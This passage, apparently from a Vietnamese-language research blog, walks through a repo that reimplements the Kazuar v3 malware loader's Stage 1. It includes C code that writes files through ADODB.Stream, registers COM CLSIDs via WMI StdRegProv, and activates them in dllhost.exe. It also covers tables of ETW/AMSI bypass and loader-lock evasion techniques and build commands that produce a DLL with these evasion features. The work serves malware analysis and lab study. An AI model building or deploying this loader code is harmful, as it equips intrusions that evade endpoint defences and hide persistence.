SAFEARRAY* psa = SafeArrayCreate(VT_UI1, 1, &bound);
SafeArrayAccessData(psa, (void**)&pArrayData);
memcpy(pArrayData, pData, cbData);
SafeArrayUnaccessData(psa);

VARIANT vData; vData.vt = VT_ARRAY | VT_UI1; vData.parray = psa;
params = (DISPPARAMS){ &vData, NULL, 1, 0 };
pStream->lpVtbl->Invoke(pStream, dispidWrite, &IID_NULL, LOCALE_USER_DEFAULT, DISPATCH_METHOD, &params, NULL, NULL, NULL);
SafeArrayDestroy(psa);

// 3. Lưu xuống đĩa với adSaveCreateOverWrite = 2 (lưu ý thứ tự args ngược trong IDispatch)
VARIANT args[2];
args[1].vt = VT_BSTR; args[1].bstrVal = SysAllocString(wszFilePath);
args[0].vt = VT_I4;   args[0].lVal = 2;
params = (DISPPARAMS){ args, NULL, 2, 0 };
pStream->lpVtbl->Invoke(pStream, dispidSave, &IID_NULL, LOCALE_USER_DEFAULT, DISPATCH_METHOD, &params, NULL, NULL, NULL);
```

<img src="/assets/images/blogs/kazuar/ref_com_file_creation.png" alt="ADODB.Stream File Creation (r136a1.dev)" style="width: 100%;" />

### Step E & F: Registering 3 CLSIDs & COM Surrogate Handoff (`src/wmi_registry.c` + `src/com_activate.c`)

Để chạy file `.NET` assembly `jtjdypzmb.yqg` vừa thả xuống đĩa, Kazuar v3 không gọi [[Regasm.exe::Assembly Registration Tool của .NET dùng để ghi các khóa CLSID/InprocServer32 khi expose .NET assembly ra COM]] (vì quá lộ liễu) mà tự tái tạo cấu trúc đăng ký COM-callable .NET assembly bằng WMI `StdRegProv` (giống Step B, tiếp tục chạy dưới danh nghĩa `wmiprvse.exe`):
* Hàm `RegisterCOMClass()` ghi 3 khóa `CLSID` lấy từ mẫu thật (`{D6BCEDD7-8E53-4769-9826-24954C975AAC}`, `{045CE7DB-2160-4067-BB86-0D54E20FA95D}`, `{5806CA31-7A57-4125-AC69-4D597BD5FE38}`) vào `HKCU\Software\Classes\CLSID\<CLSID>\InprocServer32`.
* Giá trị mặc định của [[InprocServer32::subkey trong Registry chỉ định đường dẫn DLL sẽ được nạp để cung cấp implementation cho một COM CLSID]] được đặt là **`[[mscoree.dll::thư viện lõi (COM shim) chịu trách nhiệm khởi tạo .NET CLR và nạp .NET assembly khi được kích hoạt qua COM]]`**, kèm `ThreadingModel = Both`, `CodeBase = C:\ProgramData\WindowsSupport\Packages\Drivers\jtjdypzmb.yqg`, và `RuntimeVersion = v4.0.30319`.

<img src="/assets/images/blogs/kazuar/ref_com_objects_registration_creation.png" alt="WMI Registration of 3 COM CLSIDs (r136a1.dev)" style="width: 100%;" />

Cuối cùng, `ActivateCOMClasses()` trong `src/com_activate.c` gọi `CoCreateInstance(&clsid, NULL, CLSCTX_LOCAL_SERVER, &IID_IUnknown, &pUnk)` cho từng `CLSID`. Trong mẫu Kazuar v3 thật, lời gọi này kích hoạt `mscoree.dll` nạp [[CLR::Common Language Runtime, môi trường thực thi quản lý bộ nhớ và JIT compile cho các ứng dụng .NET]] vào [[COM surrogate::process trung gian (dllhost.exe) dùng để host và chạy một In-Process COM DLL bên ngoài process gọi]] **`dllhost.exe`** và gọi hàm `EeseOleAscaUtcent` của Stage 2. Repo này dừng lại đúng tại điểm chuyển giao (`Stage 1 -> Stage 2 handoff`) để giữ an toàn khi thực thi và kiểm chứng trong lab.

```c
// src/wmi_registry.c: Đăng ký COM-callable .NET assembly qua WMI (thay cho Regasm.exe)
WmiCreateKey(pSvc, HKCU, wszInproc);
WmiSetStringValue(pSvc, HKCU, wszInproc, L"", L"mscoree.dll");
WmiSetStringValue(pSvc, HKCU, wszInproc, L"ThreadingModel", L"Both");
WmiSetStringValue(pSvc, HKCU, wszInproc, L"CodeBase", wszAssemblyPath);
WmiSetStringValue(pSvc, HKCU, wszInproc, L"RuntimeVersion", L"v4.0.30319");

// src/com_activate.c: Kích hoạt 3 CLSID qua CoCreateInstance (mscoree.dll -> CLR -> dllhost.exe)
for (int i = 0; i < 3; i++) {
    CLSID clsid;
    CLSIDFromString(g_wszKazuarCLSIDs[i], &clsid);
    IUnknown* pUnk = NULL;
    HRESULT hr = CoCreateInstance(&clsid, NULL, CLSCTX_LOCAL_SERVER, &IID_IUnknown, (LPVOID*)&pUnk);
    if (SUCCEEDED(hr) && pUnk) pUnk->lpVtbl->Release(pUnk);
}
```

<img src="/assets/images/blogs/kazuar/ref_com_surrogates.png" alt="COM Surrogate Execution via dllhost.exe (r136a1.dev)" style="width: 85%;" />

---

### Objects & APIs Reference

#### 1. Process, Thread & Hardware Debug APIs

| API / Struct | DLL / Header | Cơ chế & Tham số cốt lõi | Vai trò trong Stage 1 |
| :--- | :--- | :--- | :--- |
| `CreateToolhelp32Snapshot`, `Thread32First`, `Thread32Next` | `kernel32.dll` / `tlhelp32.h` | Chụp snapshot (`TH32CS_SNAPTHREAD`) toàn bộ `thread` trên hệ thống để duyệt `THREADENTRY32`. | Liệt kê các `thread` cùng `PID` với `hpbprndi.exe` (`thread_suspend.c`). |
| `OpenThread`, `SuspendThread`, `ResumeThread` | `kernel32.dll` / `processthreadsapi.h` | Mở quyền `THREAD_SUSPEND_RESUME` để tạm dừng và khôi phục `thread` khác. | Đóng băng đa luồng tránh `race condition` khi sửa `DrX` hoặc ghi `trampoline`. |
| `AddVectoredExceptionHandler` | `kernel32.dll` / `errhandlingapi.h` | Đăng ký `VehHandler` với `First = 1` để chạy trước `SEH`. | Bắt ngoại lệ `EXCEPTION_SINGLE_STEP` (`0x80000004`) do hardware breakpoint phát sinh. |
| `GetThreadContext`, `CONTEXT_DEBUG_REGISTERS` | `kernel32.dll` / `winnt.h` | Đọc cấu trúc `CONTEXT` chứa các thanh ghi debug `Dr0`..`Dr7`. | Chuẩn bị địa chỉ `NtTraceControl` (`Dr0`), `AmsiScanBuffer` (`Dr1`) và cờ bật `Dr7`. |
| `NtContinue` | `ntdll.dll` | Native API nạp trực tiếp `CONTEXT` mới vào CPU mà không qua `SetThreadContext`. | Kích hoạt ngay hardware breakpoint trên CPU (`evasion_etw_amsi.c`). |

#### 2. Stack Walk & Control Flow Redirection APIs

| API / Symbol | DLL / Header | Cơ chế & Tham số cốt lõi | Vai trò trong Stage 1 |
| :--- | :--- | :--- | :--- |
| `RtlCaptureContext` | `ntdll.dll` / `winnt.h` | Chụp `CONTEXT` hiện tại (thanh ghi `RIP`, `RSP`, `RBP`) làm điểm xuất phát. | Khởi tạo dữ liệu đầu vào cho `StackWalk64` (`control_flow.c`). |
| `SymInitialize`, `StackWalk64`, `SymFromAddr` | `dbghelp.dll` / `dbghelp.h` | Duyệt ngược từng `STACKFRAME64` và phân giải tên hàm từ địa chỉ trả về. | Tìm `return address` của `LoadLibraryA/W/ExA/ExW` trên call stack. |
| `VirtualProtect` | `kernel32.dll` / `memoryapi.h` | Đổi quyền trang nhớ tạm thời sang `PAGE_EXECUTE_READWRITE` (`0x40`). | Cho phép ghi đè `trampoline` 13 bytes (`MOV R10; CALL R10`) và gỡ hook sạch sẽ. |
| `TargetFunction` (`target.asm`) | `target.obj` (`ml64.exe`) | Nhánh 1 lấy địa chỉ `.text` (`call; pop rax`); nhánh 2 (`0x50 0x56`) gỡ hook và chạy payload. | Thoát khỏi `Loader Lock` khi `LoadLibrary` `RET` về caller. |

#### 3. Cryptography & WMI Registry Objects

| API / Object | DLL / Header | Cơ chế & Tham số cốt lõi | Vai trò trong Stage 1 |
| :--- | :--- | :--- | :--- |
| `BCryptOpenAlgorithmProvider`, `BCryptHashData`, `BCryptDecrypt` | `bcrypt.dll` / `bcrypt.h` | Windows CNG suy xuất Key (`SHA-256`), IV (`MD5`) và giải mã `AES-256-CBC`. | Giải mã Stage 2 `.NET` assembly (`jtjdypzmb.yqg`) trong memory (`decrypt_payload.c`). |
| `CLSID_WbemLocator`, `IWbemServices::ExecMethod` | `wbemuuid.lib` / `wbemidl.h` | Kết nối WMI namespace `ROOT\DEFAULT` và gọi method trên `StdRegProv`. | Ủy quyền việc tạo khóa/ghi Registry sang `wmiprvse.exe` (`wmi_registry.c`). |
| `CLSID_WbemContext` | `wbemuuid.lib` / `wbemidl.h` | Đặt `__ProviderArchitecture = 64` và `__RequiredArchitecture = 64`. | Ép WMI đọc/ghi nhánh Registry 64-bit thật, bỏ qua WOW64 Redirector. |
| `CoSetProxyBlanket` | `ole32.dll` / `objbase.h` | Cấu hình `RPC_C_IMP_LEVEL_IMPERSONATE` cho proxy WMI. | Cấp quyền mạo danh để `StdRegProv` ghi vào `HKCU`. |

#### 4. COM Shell, Stream & Activation Objects

| Object / Interface / API | DLL / CLSID | Cơ chế & Tham số cốt lõi | Vai trò trong Stage 1 |
| :--- | :--- | :--- | :--- |
| `CoInitialize`, `CoCreateInstance` | `ole32.dll` / `objbase.h` | Khởi tạo COM apartment và tạo instance theo `CLSCTX_INPROC_SERVER` / `CLSCTX_LOCAL_SERVER`. | Kết nối in-process COM (`ADODB.Stream`) hoặc out-of-process COM (`explorer.exe`, `dllhost.exe`). |
| `CLSID_ShellWindows` (`IShellWindows`) | `explorer.exe` / `exdisp.h` | Đi qua `IDispatch`: `Item(0)` -> `.Document` -> `.Application` -> `.NameSpace` -> `.NewFolder`. | Tạo thư mục `C:\ProgramData\WindowsSupport\Packages\Drivers` dưới danh nghĩa `explorer.exe`. |
| `ADODB.Stream` | `msado15.dll` / `{00000566-...}` | Đặt `Type = 1`, `Mode = 3`, `Open()`, `Write(SAFEARRAY)`, `SaveToFile(..., 2)`, `Close()`. | Ghi `jtjdypzmb.yqg` xuống đĩa qua COM để tránh hook `CreateFileW`/`WriteFile`. |
| `InprocServer32` -> `mscoree.dll` | `mscoree.dll` / `dllhost.exe` | Đăng ký `CodeBase` + `RuntimeVersion = v4.0.30319`, kích hoạt `CoCreateInstance(CLSCTX_LOCAL_SERVER)`. | Nạp .NET CLR vào COM surrogate `dllhost.exe` (điểm handoff sang Stage 2). |

---

## Hands-on Lab: Building and Testing the Repo

### How `build.py` Works Under the Hood

Phiên bản `build.py` mới tách biệt rõ hai nhóm macro khi tự động sinh file `src/config.h`:
1. **`CORE_FEATURES` (luôn bật)**: Tự động `#define` cả 4 macro `ENABLE_WMI_REGISTRY`, `ENABLE_ADODB_WRITE`, `ENABLE_COM_ACTIVATE`, và `ENABLE_DECRYPT_PAYLOAD` vào `src/config.h` trong mọi lần build để đảm bảo toàn bộ chuỗi Stage 1 luôn hoạt động đồng bộ.
2. **`EVASION_FEATURES` (toggle theo CLI)**: Dựa trên `--etw`, `--amsi`, `--thread-sus`, `--com-folder`, `--cfr` (hoặc `--all`), script bật hoặc comment (`// #define ... [DISABLED]`) từng kỹ thuật evasion tương ứng.
3. **Tìm toolchain & compile có điều kiện**: `find_vcvars()` dùng `vswhere.exe` tìm `vcvarsall.bat` (`Microsoft.VisualStudio.Component.VC.Tools.x86.x64`). Sau đó `compile_dll()`:
   * Chỉ gọi `ml64.exe /nologo /c /Fo build/obj/target.obj src/target.asm` khi bật `--cfr`.
   * Biên dịch toàn bộ 10 file C (`dllmain.c`, `logger.c`, `evasion_etw_amsi.c`, `control_flow.c`, `com_folder.c`, `thread_suspend.c`, `wmi_registry.c`, `adodb_stream.c`, `com_activate.c`, `decrypt_payload.c`) bằng `cl.exe /nologo /O2 /W3 /LD`.
   * Luôn link các thư viện lõi `kernel32.lib`, `user32.lib`, `ole32.lib`, `oleaut32.lib`, `wbemuuid.lib`, `bcrypt.lib`; tự động thêm `dbghelp.lib` nếu bật `--cfr` và `amsi.lib` nếu bật `--amsi`, xuất ra `build/hpbprndiLOC.dll`.

### Build Commands

Tại thư mục gốc của repo (yêu cầu Visual Studio với workload *Desktop development with C++*):

```powershell
# 1. Xem danh sách evasion flags và core features
python build.py --list

# 2. Chỉ sinh src/config.h (tắt hết evasion, chỉ giữ core Stage 1) để kiểm tra cấu hình
python build.py --no-compile

# 3. Build DLL chỉ bật CFR + ETW + AMSI (tắt COM folder & thread suspend)
python build.py --cfr --etw --amsi

# 4. Build đầy đủ tất cả Core + 5 Evasion features vào build/hpbprndiLOC.dll
python build.py --all
```

### Theory-to-Lab Mapping

* **Quan sát `wmiprvse.exe` và `explorer.exe` trong Process Monitor**: Khi nạp `hpbprndiLOC.dll` (build với `--all`), hãy lọc theo `RegSetValue` và `CreateFile`: thao tác tạo key `HKCU\Software\Classes\CLSID\{00000566-...}` và 3 CLSID của Stage 2 sẽ xuất phát từ `wmiprvse.exe`, còn thao tác tạo thư mục `C:\ProgramData\WindowsSupport\Packages\Drivers` xuất phát từ `explorer.exe`.
* **Kiểm chứng `ADODB.Stream` vs `CreateFile`**: Đặt breakpoint hoặc theo dõi `OutputDebugString` qua DebugView để thấy `WriteFileViaADODB` ghi file `jtjdypzmb.yqg` qua `IDispatch::Invoke("SaveToFile")` sau khi `CopyADODBStreamRegistration()` hoàn tất.
* **Kiểm chứng `Loader Lock` vs `CFR`**: So sánh log khi build `--all` (tạo thư mục và ghi file chỉ chạy sau khi `DllMain` thoát và `LoadLibrary` quay về `target.asm`) với khi bỏ `--cfr` (`dllmain.c` chạy `ExecuteStage1Payload()` trực tiếp trong `DllMain`).

---

## Conclusion

Bằng cách ghép nối 3 POC evasion (`PatchlessEtwAndAmsiBypass`, `LoadLibraryControlFlowRedirection`, `ShellWindowComFolderCreate`) với toàn bộ chuỗi payload Stage 1 (`decrypt_payload.c`, `wmi_registry.c`, `adodb_stream.c`, `com_activate.c`), repo này cài đặt đầy đủ bức tranh kỹ thuật của Kazuar v3 Loader như bài phân tích trên `r136a1.dev`: ẩn mình khỏi `Loader Lock` bằng stack walk + 13-byte trampoline, né memory integrity check bằng `Dr0`/`Dr1` + `NtContinue`, và phân tán dấu vết Registry/Filesystem/Execution sang `wmiprvse.exe`, `explorer.exe`, và `dllhost.exe`.
